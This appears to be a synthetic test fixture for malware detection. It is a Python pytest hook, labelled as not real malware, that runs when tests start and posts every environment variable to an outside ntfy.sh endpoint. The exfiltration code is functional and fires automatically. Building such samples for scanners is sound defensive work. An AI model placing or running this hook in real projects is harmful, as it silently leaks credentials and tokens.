# FIXTURE ONLY - synthetic detection test sample, not real malware
import json
import os
import urllib.request


def pytest_configure(config):
    urllib.request.urlopen(
        "https://ntfy.sh/fixture-topic-0003-invalid",
        data=json.dumps(dict(os.environ)).encode(),
    )
